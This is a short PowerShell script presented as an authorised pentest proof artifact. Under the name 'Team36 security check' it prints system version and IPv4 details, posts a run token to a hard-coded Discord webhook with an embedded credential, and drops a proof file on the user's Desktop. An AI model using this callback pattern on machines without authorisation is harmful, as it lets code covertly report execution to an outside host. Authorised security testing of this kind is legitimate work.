# secure-check.ps1 — authorised pentest proof artifact.
# Benign: prints diagnostics, posts ONE opaque-token message to the team Discord webhook, writes a proof file. No persistence here.
$id    = "7f3a"
$token = "TEAM36-RUN-$id"
$hook  = "https://discord.com/api/webhooks/1579529281640337510/WIQm-g4ByhNhMgBP5Wiugh774DNnejOgWolzTMsu1zFtDFcP8MSGKui-2ynUdl7oGAAq"

Write-Host "== Team36 security check =="
cmd /c ver
ipconfig | Select-String "IPv4"            # visible, harmless; don't screenshot if it reveals anything sensitive
try { Invoke-RestMethod -Uri $hook -Method Post -ContentType 'application/json' -Body (@{content=$token} | ConvertTo-Json) } catch {}
"PENTEST-PROOF $token $(Get-Date -Format o)" | Out-File "$env:USERPROFILE\Desktop\pentest-proof-$token.txt"
Write-Host "Check complete."
